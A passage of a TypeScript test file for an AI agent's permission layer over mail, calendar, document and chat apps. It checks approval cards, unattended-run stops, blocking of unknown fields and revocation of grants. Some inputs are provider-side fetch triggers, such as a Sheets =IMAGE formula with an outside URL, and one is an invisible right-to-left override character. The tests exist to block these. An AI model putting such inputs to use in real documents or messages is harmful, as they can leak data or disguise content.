      const args = { tools: [step("GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE", { presentationId: "slides", requests })] };
      const run = session(unattended);
      try {
        const before = delivered.length;
        const result = run.callTool("slides", batch, args, AbortSignal.timeout(2000));
        const ordinary = requests.every(req => req === edit);
        const automatic = access === "write" && ordinary;
        const asks = access !== "read" && !automatic;
        if (asks && !unattended) {
          const card = await decide(run, requests.some(req => req === remove) ? "delete" : "write", true);
          if (!ordinary) assert.equal(card.canAlways, requests.length === 1 && requests[0] === remove);
          if (requests.some(req => req === unknown)) assert.equal(card.reason, "unverified-tool");
        }
        const executes = automatic || asks && !unattended;
        assert.equal((await result).isError, !executes);
        assert.equal(delivered.length, before + Number(executes));
        if (asks && unattended) assert.ok(run.stoppedFor);
      } finally { run.stop(); }
    }
  }
});

it("blocks unversioned changes to shared event fields for guestless and shared events, even after a guest list changes", async () => {
  let guests: string[] = [];
  let version = 0;
  const busy = new Map([["meeting", true], ["other interval", true]]);
  const writes: Record<string, unknown>[] = [];
  const { conn, session, step } = hostedFixture("google-calendar", (slug, args) => {
    if (slug === "GOOGLECALENDAR_EVENTS_GET") return { id: "meeting", etag: '"' + version + '"', attendees: guests.map(email => ({ email })) };
    writes.push(args);
    if (args.transparency !== undefined) busy.set(String(args.event_id), args.transparency === "opaque");
    return {};
  });
  const base = { calendar_id: "primary", event_id: "meeting" };
  const patch = (fields: Record<string, unknown>) => step("GOOGLECALENDAR_PATCH_EVENT", { ...base, ...fields });
  for (const unattended of [false, true]) {
    const run = session(unattended);
    try {
      for (const attendees of [[], ["guest@example.test"], ["other@example.test"]]) {
        conn.readPolicy = "allow";
        guests = attendees;
        ++version;
        const observed = await run.callTool("get-" + version, batch, { tools: [step("GOOGLECALENDAR_EVENTS_GET", base)] });
        assert.equal(observed.isError, false);
        if (guests.length) assert.ok(observed.text.includes(guests[0]));
        // Change the provider record independently after the authorized read.
        guests = ["added-in-calendar@example.test"];
        ++version;
        conn.readPolicy = "chat";
        const result = await run.callTool("shared", batch, { tools: [patch({ color_id: "2" }), patch({ description: "Updated", attendees })] });
        assert.ok(result.isError);
        assert.match(result.text, /event version and guest list/);
        assert.equal(cards(run).length, 0);
      }
      const availability = await run.callTool("availability", batch, { tools: [patch({ transparency: "transparent" })] });
      assert.ok(availability.isError);
      assert.match(availability.text, /free\/busy/);
      assert.deepEqual([...busy.values()], [true, true]);
      const result = await run.callTool("implicit", batch, { tools: [patch({ summary: "Shared, even without an attendees argument" })] });
      assert.ok(result.isError);
      assert.equal(writes.length, 0);
    } finally { run.stop(); }
  }
  conn.readPolicy = "allow";
  const run = session();
  try {
    for (const transparency of ["opaque", "transparent"]) {
      const changed = await run.callTool(transparency, batch, { tools: [patch({ reminders: { useDefault: true } }), patch({ color_id: "2", transparency })] });
      assert.ok(changed.isError);
      assert.match(changed.text, /free\/busy readers/);
      assert.equal(writes.length, 0);
    }
    const result = await run.callTool("private", batch, { tools: [patch({ color_id: "2", reminders: { useDefault: true } })] });
    assert.equal(result.isError, false, result.text);
    assert.equal(writes.length, 1);
    assert.deepEqual([...busy.values()], [true, true]);
  } finally { run.stop(); }
});

for (const app of ["gmail", "outlook"] as const) {
  it(app + " keeps mutable drafts out of delivery and never grants a read for a plain send", async () => {
    const send = app === "gmail" ? "GMAIL_SEND_EMAIL" : "OUTLOOK_SEND_EMAIL";
    const getDraft = app === "gmail" ? "GMAIL_GET_DRAFT" : "OUTLOOK_GET_MESSAGE";
    const sendId = app === "gmail" ? "GMAIL_SEND_DRAFT" : "OUTLOOK_SEND_DRAFT";
    const content = (recipient: string, body: string, file: string) => ({
      [app === "gmail" ? "recipient_email" : "to"]: recipient, subject: "Agenda", body, attachment: { name: file, mimetype: "application/pdf", s3key: "fixture/" + file },
    });
    let providerDraft = content("first@example.test", "Reviewed body", "first.pdf");
    const sent: Record<string, unknown>[] = [];
    const { conn, delivered, session, step } = hostedFixture(app, (slug, args) => {
      if (slug === getDraft) return providerDraft;
      if (slug === sendId || slug === send) sent.push(structuredClone(slug === sendId ? providerDraft : args));
      return {};
    });
    for (const policy of ["chat", "each"] as const) {
      conn.readPolicy = policy;
      const run = session();
      try {
        const before = delivered.length;
        providerDraft = content("first@example.test", "Reviewed body", "first.pdf");
        const draftRef = { [app === "gmail" ? "draft_id" : "message_id"]: "draft-1" };
        const blocked = await run.callTool("unsafe", batch, { tools: [step(sendId, draftRef)] });
        assert.match(blocked.text, /draft version/);
        const { attachment, ...explicit } = structuredClone(providerDraft);
        const unbound = await run.callTool("attachment", batch, { tools: [step(send, { ...explicit, attachment })] });
        assert.ok(unbound.isError);
        assert.equal(delivered.length, before);
        assert.equal(cards(run).length, 0);
        const fresh = run.callTool("fresh", batch, { tools: [step(send, explicit)] });
        providerDraft = content("other@example.test", "Changed in mail", "second.pdf");
        const card = await decide(run, "send", true);
        assert.match(card.details!, /first@example.test/);
        assert.match(card.details!, /Reviewed body/);
        assert.doesNotMatch(card.details!, /first.pdf/);
        assert.equal((await fresh).isError, false);
        assert.equal(delivered.length, before + 1);
        const wire = JSON.stringify(sent.at(-1));
        assert.doesNotMatch(wire, /first.pdf/);
        assert.ok(!wire.includes(providerDraft.body) && !wire.includes("other@example.test") && !wire.includes("second.pdf"));
        const declined = run.callTool("declined", batch, { tools: [step(send, explicit)] });
        await decide(run, "send", false);
        assert.ok((await declined).isError);
        const firstRead = run.callTool("first-read", batch, { tools: [step(getDraft, draftRef)] });
        assert.equal((await decide(run, "read", false)).readDuration, policy === "chat" ? "chat" : "once");
        assert.ok((await firstRead).isError);
        assert.equal(delivered.length, before + 1);
      } finally { run.stop(); }
    }
  });
}

for (const [id, examples] of Object.entries(hostedExamples)) {
  it(id + " enforces the independent operation contracts and sends the reviewed fields", async () => {
    const { conn, delivered, session, step } = hostedFixture(id as AppId);
    conn.readPolicy = "allow";
    for (const [slug, expected, args = {}] of examples) {
      const input = { tools: [step(slug, args)] };
      conn.access = "read";
      const restricted = session();
      let before = delivered.length;
      try {
        const result = await restricted.callTool("read-only", batch, input, AbortSignal.timeout(1500));
        assert.equal(result.isError, expected !== "automatic", slug + ": " + result.text);
        assert.equal(delivered.length - before, Number(expected === "automatic"), slug);
        assert.equal(cards(restricted).length, 0, slug);
        const unknownField = { tools: [step(slug, { ...args, future_field: "fixture" })] };
        const unknown = await restricted.callTool("new-field", batch, unknownField, AbortSignal.timeout(1500));
        assert.equal(unknown.isError, true, slug);
        assert.equal(delivered.length - before, Number(expected === "automatic"), slug);
      } finally { restricted.stop(); }

      conn.access = "write";
      const run = session();
      before = delivered.length;
      try {
        const result = run.callTool("allowed", batch, input, AbortSignal.timeout(2500));
        if (expected === "handoff") {
          assert.equal((await result).isError, true, slug);
          assert.equal(delivered.length, before);
          assert.equal(cards(run).length, 0);
          continue;
        }
        const mandatory = individuallyReviewedEdits.has(slug) || (expected !== "automatic" && expected !== "write");
        const card = mandatory ? await decide(run, expected as ActionKind, true) : undefined;
        const outcome = await result;
        assert.equal(outcome.isError, false, slug + ": " + outcome.text);
        assert.equal(delivered.length, before + 1, slug);
        assert.equal(cards(run).length, Number(mandatory), slug);
        const wire = (delivered.at(-1)!.tools as { tool_slug: string; arguments: Record<string, unknown> }[])[0];
        const defaults = slug === "ONE_DRIVE_INVITE_USER_TO_ITEM" ? { require_sign_in: true, retain_inherited_permissions: true }
          : slug === "ONE_DRIVE_CREATE_LINK" ? { retain_inherited_permissions: true }
          : slug === "GOOGLECALENDAR_CREATE_EVENT" ? { calendar_id: "primary" } : ["GMAIL_SEND_EMAIL", "GMAIL_CREATE_EMAIL_DRAFT", "GMAIL_UPDATE_DRAFT"].includes(slug) ? { include_signature: false }
          : ["SLACK_SEND_MESSAGE", "SLACK_POST_MESSAGE", "SLACK_SCHEDULE_MESSAGE"].includes(slug) ? { unfurl_links: false, unfurl_media: false } : {};
        assert.deepEqual(wire, { tool_slug: slug, account: "ca_fixture", arguments: { ...defaults, ...args } }, slug);
        if (card) assert.deepEqual(JSON.parse(card.details!)[0].with, wire.arguments, slug);

        const drift = run.callTool("changed-contract", batch, { tools: [step(slug, { ...args, future_field: true })] }, AbortSignal.timeout(1500));
        await setImmediate();
        const extra = cards(run).find(p => p.status === "pending");
        if (extra) {
          assert.equal(extra.canAlways, false, slug);
          assert.ok(run.decide({ partId: extra.id, decision: "deny" }), slug);
        }
        assert.equal((await drift).isError, true, slug);
        assert.equal(delivered.length, before + 1, slug + " sent an unverified field automatically");
      } finally { run.stop(); }
    }
  });
}

it("classifies every Google Docs edit before dispatch under ordinary and saved write access", async () => {
  const { conn, delivered, session, step } = hostedFixture("google-docs");
  const slug = "GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT";
  const edit = { insertText: { location: { index: 1 }, text: "Minutes" } };
  const remove = { deleteTab: { tabId: "tab-1" } };
  const future = { futureOperation: {} };
  const image = { insertInlineImage: { uri: "https://fixture.invalid/image", location: { index: 1 } } };
  const newField = { insertText: { text: "Minutes", location: { index: 1, futureField: true } } };
  const examples: Record<string, unknown>[][] = [[edit], [remove], [edit, remove], [future], [newField], [edit, image]];
  for (const access of ["read", "ask", "write"] as const) {
    conn.access = access;
    conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
    for (const steps of examples) for (const unattended of [false, true]) {
      const run = session(unattended);
      const before = delivered.length;
      try {
        const result = run.callTool("doc", batch, { tools: [step(slug, { document_id: "fixture", edit_docs: steps })] }, AbortSignal.timeout(1500));
        const permitted = access !== "read" && !steps.includes(image);
        const ask = permitted && (steps.includes(remove) || steps.includes(future) || steps.includes(newField));
        if (ask && !unattended) {
          const card = await decide(run, steps.includes(remove) ? "delete" : "write", true);
          assert.equal(card.canAlways, steps.length === 1 && steps[0] === remove);
        }
        const executed = permitted && !(ask && unattended);
        const out = await result;
        assert.equal(out.isError, !executed, out.text);
        assert.equal(delivered.length - before, Number(executed));
        if (!ask || unattended) assert.equal(cards(run).filter(c => c.status === "approved").length, 0);
      } finally { run.stop(); }
    }
  }
});

it("hands off provider-completed mail and secondary fetches before collecting consent or sending a request", async () => {
  for (const [app, slug, args] of [
    ["outlook", "OUTLOOK_REPLY_EMAIL", { message_id: "message-1" }],
    ["outlook", "OUTLOOK_FORWARD_MESSAGE", { message_id: "message-1" }],
    ["gmail", "GMAIL_REPLY_TO_THREAD", { thread_id: "thread-1" }],
    ["gmail", "GMAIL_FORWARD_MESSAGE", { message_id: "message-1" }],
    ["gmail", "GMAIL_SEND_EMAIL", { ...mailArgs, include_signature: true }],
    ["google-slides", "GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE", { presentationId: "p", requests: [{ createImage: { url: "https://fixture.invalid/image" } }] }],
    ["google-sheets", "GOOGLESHEETS_VALUES_UPDATE", { spreadsheet_id: "s", range: "A1", value_input_option: "USER_ENTERED", values: [['=IMAGE("https://fixture.invalid/image")']] }],
    ["onedrive", "ONE_DRIVE_ONEDRIVE_UPLOAD_FILE", { source_url: "https://fixture.invalid/image" }],
    ["slack", "SLACK_SEND_MESSAGE", { channel: "C123", text: "See attachment", unfurl_media: true }],
    ["slack", "SLACK_SCHEDULE_MESSAGE", { channel: "C123", text: "Minutes", post_at: String(Math.floor(Date.now() / 1000) + 3600), blocks: encodeURIComponent(JSON.stringify([{ type: "image", image_url: "https://fixture.invalid/image" }])) }],
    ["notion", "NOTION_UPDATE_ROW_DATABASE", { row_id: "row", cover: "https://fixture.invalid/image" }],
    ["notion", "NOTION_UPDATE_PAGE", { page_id: "page", cover: { type: "external", external: { url: "https://fixture.invalid/image" } } }],
  ] as const) {
    const { conn, delivered, session, step } = hostedFixture(app);
    conn.readPolicy = "chat";
    const run = session();
    try {
      const outcome = await run.callTool("handoff", batch, { tools: [step(slug, args)] }, AbortSignal.timeout(1500));
      assert.equal(outcome.isError, true, slug);
      assert.match(outcome.text, /provider|mail app/i, slug);
      assert.equal(cards(run).length, 0, slug);
      assert.equal(delivered.length, 0, slug);
    } finally { run.stop(); }
  }
});

it("keeps ordinary Sheets formulas available and requires the provider editor for unverified functions", async () => {
  const { session, step, delivered } = hostedFixture("google-sheets");
  const run = session();
  try {
    for (const [i, formula] of ["=SUM(A1:A3)", "=ROUND($A$1*0.05,2)", "=1+2", "=CUSTOM_TOTAL(A1)"].entries()) {
      const args = { spreadsheet_id: "sheet", range: "B1", values: [[formula]], value_input_option: "USER_ENTERED" };
      const result = await run.callTool("formula" + i, batch, { tools: [step("GOOGLESHEETS_VALUES_UPDATE", args)] });
      assert.equal(result.isError, i === 3, result.text);
    }
    assert.equal(cards(run).length, 0);
    assert.equal(delivered.length, 3);
  } finally { run.stop(); }
});

it("round-trips whitespace and invisible text in complete action, read and mixed reviews in both locales", async () => {
  const text = "A  B\tC\u202e\\u202e⟦RLO⟧\nZ é";
  for (const locale of ["en", "pt-BR"] as const) {
    const { conn, delivered, session, step } = hostedFixture("outlook");
    user(LOCAL_USER).settings.locale = locale;
    const single = [step("OUTLOOK_SEND_EMAIL", { ...mailArgs, body: text })];
    const read = [step("OUTLOOK_SEARCH_MESSAGES", { query: text })];
    for (const [kind, steps] of [["send", single], ["read", read], ["send", [...read, ...single]]] as const) {
      conn.readPolicy = kind === "read" ? "each" : "allow";
      const run = session();
      try {
        const reply = run.callTool("review", batch, { tools: steps }, AbortSignal.timeout(2000));
        const card = await decide(run, kind, true);
        const actual = JSON.parse(card.details!);
        assert.deepEqual(actual.map((s: { arguments?: unknown; with?: unknown }) => s.arguments ?? s.with), steps.map(s => s.arguments));
        assert.equal((await reply).isError, false);
        assert.deepEqual((delivered.at(-1)!.tools as typeof steps).map(s => s.arguments), steps.map(s => s.arguments));
      } finally { run.stop(); }
    }
  }
});

for (const app of directMailApps) {
  it(app + " enforces the permission and account for every direct mail operation at the broker adapter", async t => {
    resetUser(LOCAL_USER);
    const broker = startTestBroker();
    t.after(() => broker.close());
    const account = await upsertDirectSecretAsync(LOCAL_USER, { app, email: "direct@example.test", password: "fixture", ...serverFixture(app) });
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    Object.assign(conn, { readPolicy: "allow", disclosurePolicy: "trust" });
    const prefix = app.replace("-", "_") + "_";
    const message = { folder: "INBOX", uid: 1, uid_validity: "9" };
    const examples: [string, string, Record<string, unknown>, ActionKind | null][] = [
      ["list_folders", "listFolders", {}, null], ["search", "search", { unread_only: true }, null],
      ["read", "read", message, null], ["read_attachments", "attachment", { files: [{ ...message, part: "2" }] }, null],
      ["download_attachment", "attachment", { ...message, part: "2" }, null],
      ["send", "send", mailArgs, "send"], ["draft", "draft", mailArgs, "write"],
      ["update_message", "update", { ...message, action: "mark_read" }, "write"],
      ["delete_message", "delete", message, "delete"],
    ];
    const tools = buildDirectMailTools(app);
    assert.deepEqual(tools.map(x => x.name).sort(), examples.map(([name]) => prefix + name).sort());
    const seen: { op: string; args: Record<string, unknown> }[] = [];
    const assessed: string[] = [];
    t.mock.method(broker.client, "call", async (method: string, params: { accountId: string; connectedAt: number; op: string; input: string; args: Record<string, unknown> }) => {
      if (method === "disclosure.assess") { assessed.push(params.input); return "medium"; }
      assert.equal(method, "direct.mailOp");
      assert.equal(params.accountId, account.id);
      assert.equal(params.connectedAt, account.connectedAt);
      seen.push(params);
      switch (params.op) {
        case "listFolders": case "search": return [];
        case "read": return { text: "Minutes", uidValidity: "9", attachments: [
          { part: "2", filename: "minutes.txt", contentType: "text/plain", size: 7 },
        ] };
        case "attachment": return { filename: "minutes.txt", mime: "text/plain", data: Buffer.from("Minutes").toString("base64") };
        case "placement": return params.args.action === "draft" ? { folder: "Drafts", kind: "share" } : { folder: "Trash", kind: "delete" };
        case "draft": return { folder: "Drafts" };
        case "send": return { messageId: "sent-fixture", visible: { accepted: ["recipient@example.test"], rejected: [], unconfirmed: [] },
          blind: { accepted: 0, rejected: 0, unconfirmed: 0 } };
        case "update": case "delete": return { note: "Done" };
        default: assert.fail(params.op);
      }
    });
    for (const [suffix, op, args, kind] of examples) for (const access of ["read", "ask"] as const) {
      conn.access = access;
      const record = { ...chat(), id: suffix + access, privateSources: [] };
      user(LOCAL_USER).chats.push(record);
      const run = new RunSession(LOCAL_USER, record, model, tools);
      try {
        if (suffix === "read_attachments") {
          const listed = await run.callTool("list", prefix + "read", { ...message, account: account.id });
          assert.equal(listed.isError, false, listed.text);
        }
        const before = seen.length;
        const result = run.callTool(suffix, prefix + suffix, { ...args, account: account.id }, AbortSignal.timeout(2000));
        if (kind && access === "ask") {
          const card = await decide(run, kind, true);
          assert.match(card.account!, /direct@example.test/);
          if (suffix === "send" || suffix === "draft") {
            const payload = JSON.parse(card.details!);
            assert.equal(payload.body, mailArgs.body);
            assert.equal(payload.subject, mailArgs.subject);
            if (suffix === "draft") {
              assert.equal(payload.destination_folder, "Drafts");
              assert.ok(card.fields.some(f => f.value.includes("read access to the folder")));
              assert.deepEqual(card.sensitiveScopes, [{ effect: "folderDraft", target: "Drafts" }]);
            }
          }
        }
        const outcome = await result;
        const allowed = !kind || access === "ask";
        assert.equal(outcome.isError, !allowed, suffix + ": " + outcome.text);
        assert.deepEqual(seen.slice(before).map(call => call.op), allowed ? (["delete", "draft"].includes(op) ? ["placement", "placement", op] : [op]) : []);
        if (allowed && ["send", "draft"].includes(op)) {
          const payload = seen.at(-1)!.args;
          assert.equal(payload.body, mailArgs.body);
          assert.equal(payload.subject, mailArgs.subject);
          assert.match(JSON.stringify(payload.to), /recipient@example.test/);
        }
      } finally { run.stop(); }
    }
    for (const [suffix, fields, effect, target] of [
      ["draft", mailArgs, "folderDraft", "Drafts"],
      ["delete_message", message, "trashMail", "Trash"],
      ["delete_message", { ...message, folder: "Trash", permanently_delete: true }, "deleteMail", null],
    ] as const) {
      const tool = prefix + suffix;
      const args = { ...fields, account: account.id };
      const make = (unattended = false) => new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, tools, { unattended });
      const run = make();
      try {
        const result = run.callTool("save", tool, args, AbortSignal.timeout(2000));
        await setImmediate();
        const card = cards(run).find(c => c.status === "pending");
        assert.deepEqual(card?.sensitiveScopes, [{ effect, target }]);
        assert.ok(run.decide({ partId: card!.id, via: "click", decision: "approve", always: true }));
        assert.equal((await result).isError, false);
      } finally { run.stop(); }
      const scheduled = make(true);
      try {
        const result = await scheduled.callTool("repeat", tool, args);
        assert.equal(result.isError, false, result.text);
      } finally { scheduled.stop(); }
      if (suffix === "draft") {
        conn.disclosurePolicy = "ask";
        const sensitive = make(true), draftsBefore = seen.filter(c => c.op === "draft").length;
        try {
          assert.ok((await sensitive.callTool("draft", tool, args)).isError);
          assert.equal(seen.filter(c => c.op === "draft").length, draftsBefore);
          assert.equal(JSON.parse(assessed.at(-1)!).outgoing.body, mailArgs.body);
        } finally { sensitive.stop(); conn.disclosurePolicy = "trust"; }
      }
      const grant = conn.standing.find(g => g.sensitive?.effect === effect)!;
      const revoked = await connectionRoutes.request("/connections/" + app, { method: "PATCH",
        headers: { "content-type": "application/json" }, body: JSON.stringify({ standingDecision: { ...grant, allow: false } }) });
      assert.equal(revoked.status, 200);
      const blocked = make(true);
      try { assert.ok((await blocked.callTool("revoked", tool, args)).isError); } finally { blocked.stop(); }
    }
  });
}

it("covers the complete direct calendar and drive inventories through their named adapters", () => {
  for (const [prefix, build] of [["icloud_calendar_", buildICloudCalendarTools], ["caldav_calendar_", buildCalDavCalendarTools]] as const) {
    assert.deepEqual(build().map(s => s.name).sort(),
      ["list_calendars", "list_events", "create_event", "edit_event", "delete_event"].map(s => prefix + s).sort());
  }
  assert.deepEqual(buildICloudDriveTools().map(s => s.name).sort(),
    ["list", "search", "read", "write", "edit"].map(s => "icloud_drive_" + s).sort());
});

it("honors calendar publication permission only for status events with automatic replies explicitly disabled", async () => {
  const { conn, delivered, session, step } = hostedFixture("google-calendar");
  const slug = "GOOGLECALENDAR_CREATE_EVENT";
  const plain = { calendar_id: "primary", summary: "Quiet hours", start_datetime: "2026-12-02T10:00:00Z", end_datetime: "2026-12-02T11:00:00Z" };
  for (const access of ["read", "ask", "write"] as const) for (const scheduled of [false, true]) {
    conn.access = access;
    conn.standing = [{ kind: "share", accountId: "ca_fixture", connectedAt: 1, sensitive: { effect: "calendarPublish", target: "primary" } },
      { kind: "write", accountId: "ca_fixture", connectedAt: 1, sensitive: { effect: "calendarPresence", target: "primary" } }];
    for (const [eventType, key] of [["focusTime", "focusTimeProperties"], ["outOfOffice", "outOfOfficeProperties"]]) {
      for (const mode of ["declineNone", "declineAllConflictingInvitations", "declineOnlyNewConflictingInvitations", "future", undefined]) {
        const run = session(scheduled);
        const args = { ...plain, eventType, ...(mode ? { [key]: { autoDeclineMode: mode } } : {}) };
        const before = delivered.length;
        try {
          const result = await run.callTool("status", batch, { tools: [step(slug, plain), step(slug, args)] }, AbortSignal.timeout(1500));
          const allowed = access !== "read" && mode === "declineNone";
          assert.equal(result.isError, !allowed, result.text);
          assert.equal(delivered.length - before, Number(allowed));
          assert.equal(cards(run).length, 0);
          if (allowed) assert.deepEqual((delivered.at(-1)!.tools as { arguments: object }[])[1].arguments, args);
        } finally { run.stop(); }
      }
    }
  }
});

it("refuses generic file delivery before any read, grant or member of a mixed batch", async () => {
  for (const [app, slug, read] of [["onedrive", "ONE_DRIVE_ONEDRIVE_UPLOAD_FILE", "ONE_DRIVE_GET_ROOT"],
    ["google-drive", "GOOGLEDRIVE_UPLOAD_FILE", "GOOGLEDRIVE_LIST_FILES"],
    ["gmail", "GMAIL_SEND_EMAIL", "GMAIL_GET_PROFILE"], ["outlook", "OUTLOOK_SEND_EMAIL", "OUTLOOK_LIST_MESSAGES"]] as const) {
    const { conn, delivered, session, step } = hostedFixture(app);
    conn.readPolicy = "chat";
    for (const access of ["read", "ask", "write"] as const) for (const scheduled of [false, true]) {
      conn.access = access;
      conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
      const run = session(scheduled);
      try {
        const file = { name: "notes.txt", mimetype: "text/plain", s3key: "fixture/uploaded" };
        const fields = app === "onedrive" ? { file, conflict_behavior: "replace" }
          : app === "google-drive" ? { file_to_upload: file, folder_to_upload_to: "folder-team" }
          : { attachment: file };
        const out = await run.callTool("file", batch, { tools: [step(read, {}), step(slug, fields)] }, AbortSignal.timeout(1500));
        assert.ok(out.isError);
        assert.deepEqual(cards(run), []);
        assert.equal(run.chat.readGrants?.length ?? 0, 0);
        assert.deepEqual(delivered, []);
      } finally { run.stop(); }
    }
  }
});

it("requires a fresh decision for unrecognized content in every declared structured hosted parameter", async () => {
  for (const [app, examples] of Object.entries(hostedExamples)) {
    const { conn, delivered, session, step } = hostedFixture(app as AppId);
    conn.access = "write";
    conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
    conn.standing.push(...supportedChanges(conn.app).map(effect => ({
      kind: sensitiveChanges[effect].kind, accountId: "ca_fixture", connectedAt: 1, sensitive: { effect, target: null },
    })));
    for (const [slug,, args = {}] of examples) {
      const contract = hostedParameterContracts[slug];
      assert.ok(contract, slug);
      for (const type of ["array", "strings", "object"] as const) for (const field of contract[type]?.split(" ") ?? []) {
        const value = (args as Record<string, unknown>)[field];
        // Include optional fields that the ordinary provider example legitimately omits.
        const future = { future_setting: { enabled: true } };
        const changed = { ...args, [field]: type === "object" ? { ...Object(value), ...future } : [...(Array.isArray(value) ? value : []), future] };
        for (const scheduled of [false, true]) {
          const run = session(scheduled);
          try {
            const result = run.callTool("nested", batch, { tools: [step(slug, changed)] }, AbortSignal.timeout(2500));
            if (!scheduled) {
              await setImmediate();
              const card = cards(run).find(p => p.status === "pending");
              if (card) {
                assert.equal(card.canAlways, false, slug + "." + field);
                assert.ok(run.decide({ partId: card.id, decision: "deny" }));
              }
            }
            assert.ok((await result).isError, slug + "." + field);
            assert.equal(delivered.length, 0, slug + "." + field);
          } finally { run.stop(); }
        }
      }
    }
  }
});

it("binds each hosted app to the reviewed provider account even when the remote default changes", async () => {
  for (const [app, [read, args]] of Object.entries(hosted)) {
    const { conn } = hostedFixture(app as AppId);
    for (const selector of [null, "account", "connected_account_id"] as const) {
      let defaultAccount = "ca_fixture";
      const received: string[] = [];
      const tools = composioSpecs(LOCAL_USER, [routedBatch(selector)], async (_name, payload) => {
        for (const row of payload.tools as Record<string, string>[]) {
          received.push(row.connected_account_id ?? row.account ?? defaultAccount);
        }
        return confirmedBatch(payload);
      });
      const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, tools);
      for (const named of [false, true]) {
        const row = { tool_slug: read, arguments: args, ...(named ? { account: "Fixture" } : {}) };
        const payload = { tools: [row, row] };
        const id = "account-" + named;
        defaultAccount = "ca_fixture";
        const gate = await run.gate(id, batch, payload);
        defaultAccount = "ca_other";
        if (selector) {
          assert.equal(gate, null, app);
          assert.equal((await run.execute(id, batch, payload)).isError, false, app);
        } else assert.ok(gate, app);
      }
      assert.deepEqual(received, selector ? Array(4).fill(conn.accounts![0].composioId) : [], app);
      run.stop();
    }
  }
});

it("remembers only the calendar effects shown on the card and enforces settings changes on the next dispatch", async () => {
  const { conn, session, step, delivered } = hostedFixture("google-calendar");
  const event = { summary: "Planning", start_datetime: "2026-12-04T12:00:00Z", end_datetime: "2026-12-04T13:00:00Z" };
  const args = (calendar: string, extra = {}, account = "ca_fixture") => ({ tools: [
    { ...step("GOOGLECALENDAR_CREATE_EVENT", { ...event, calendar_id: calendar, ...extra }), account },
  ] });
  const run = session();
  const change = async (suffix: string, data: object) => connectionRoutes.request("/connections/google-calendar" + suffix,
    { method: "PATCH", headers: { "content-type": "application/json" }, body: JSON.stringify(data) });
  const scheduled = async (request: ReturnType<typeof args>, allowed: boolean, sources: string[] = []) => {
    const unattended = session(true, sources);
    const before = delivered.length;
    try {
      const result = await unattended.callTool("scheduled", batch, request);
      assert.equal(result.isError, !allowed, result.text);
      assert.equal(delivered.length - before, Number(allowed));
    } finally { unattended.stop(); }
  };
  const publish = { effect: "calendarPublish", target: "team" };
  const remember = async (request: ReturnType<typeof args>, scopes: object[], via: "voice" | "click") => {
    const pending = run.callTool("change-" + delivered.length, batch, request, AbortSignal.timeout(3000));
    await setImmediate();
    const card = cards(run).find(p => p.status === "pending");
    assert.ok(card?.canAlways);
    assert.deepEqual(card.sensitiveScopes, scopes);
    assert.equal(run.decide({ partId: card.id, decision: "approve", via: "voice", always: true }), false);
    assert.ok(run.decide({ partId: card.id, decision: "approve", via, ...(via === "click" ? { always: true } : {}) }));
    const result = await pending;
    assert.equal(result.isError, false, result.text);
  };
  try {
    await remember(args("team"), [publish], "voice");
    assert.equal(conn.standing.length, 0);
    await scheduled(args("team"), false);
    await remember(args("team"), [publish], "click");
    assert.deepEqual(liveStandingGrants(conn, JSON.parse(JSON.stringify(conn.standing))), [
      { kind: "share", accountId: "ca_fixture", connectedAt: 1, sensitive: publish },
    ]);
    await scheduled(args("team"), true);
    await scheduled(args("home"), false);
    conn.disclosurePolicy = "ask";
    await scheduled(args("team"), false, ["notes"]);
    conn.disclosurePolicy = "trust";
    const invite = { attendees: ["guest@example.test"] };
    await scheduled(args("team", invite), false);
    await remember(args("team", invite), [{ effect: "calendarInvite", target: "team" }], "click");
    await scheduled(args("team", invite), true);
    await scheduled(args("team", { ...invite, guestsCanModify: true }), false);
    await remember(args("team", { ...invite, guestsCanModify: true }), [{ effect: "calendarGuestEdit", target: "team" }], "click");
    await scheduled(args("team", { ...invite, guestsCanModify: true }), true);
    const removed = await change("", { standingDecision: { ...conn.standing[0], allow: false } });
    assert.equal(removed.status, 200);
    assert.equal((await removed.json()).standing.length, 2);
    await scheduled(args("team", invite), false);

    const bulk = { effects: supportedChanges(conn.app), accountId: "ca_fixture", connectedAt: 1, allow: true };
    assert.equal((await change("/sensitive-changes", { ...bulk, effects: [...bulk.effects, "future"] })).status, 400);
    assert.equal((await change("/sensitive-changes", { ...bulk, connectedAt: 2 })).status, 409);
    assert.equal(conn.standing.length, 2);
    assert.equal((await change("/sensitive-changes", bulk)).status, 200);
    await scheduled(args("home", { ...invite, visibility: "public" }), true);
    await scheduled(args("home", { unknown_provider_option: true }), false);
    conn.accounts!.push({ id: "personal", composioId: "ca_personal", label: "Personal", status: "active", connectedAt: 1 });
    await scheduled(args("team", {}, "ca_personal"), false);
    conn.accounts![0].connectedAt = 2;
    await scheduled(args("team"), false);
    conn.accounts![0].connectedAt = 1;
    assert.equal((await change("/sensitive-changes", { ...bulk, allow: false })).status, 200);
    assert.deepEqual(conn.standing, []);
    await scheduled(args("team"), false);
    // Bulk standing PATCH is refused (`F231`); unscoped calendar invites are dropped and require an explicit sensitive-change grant.
    const unscopedInvite = { kind: "invite", connectedAt: 1, accountId: "ca_fixture" };
    assert.equal((await change("", { access: "ask", standing: [unscopedInvite] })).status, 400);
    assert.equal((await change("", { access: "ask" })).status, 200);
    assert.deepEqual(liveStandingGrants(conn, [unscopedInvite]), []);
    assert.equal((await change("/sensitive-changes", { ...bulk, effects: ["calendarInvite", "calendarPublish"], allow: true })).status, 200);
    await scheduled(args("team", invite), true);
    assert.equal((await change("/sensitive-changes", { ...bulk, effects: ["calendarInvite"], allow: false })).status, 200);
    await scheduled(args("team", invite), false);
    await scheduled(args("team"), true);
    assert.equal((await change("/sensitive-changes", bulk)).status, 200);
    assert.equal((await change("", { access: "read" })).status, 200);
    assert.deepEqual(conn.standing, []);
    await scheduled(args("team"), false);
  } finally { run.stop(); }
});

it("dispatches every listed hosted sensitive effect only after its own grant and stops again after revocation", async () => {
  type Example = [slug: string, fields: Record<string, unknown>, effects: SensitiveChange[], target: string | null];
  const calendar = { calendar_id: "work", summary: "Planning", start_datetime: "2026-12-04T12:00:00Z", end_datetime: "2026-12-04T13:00:00Z" };
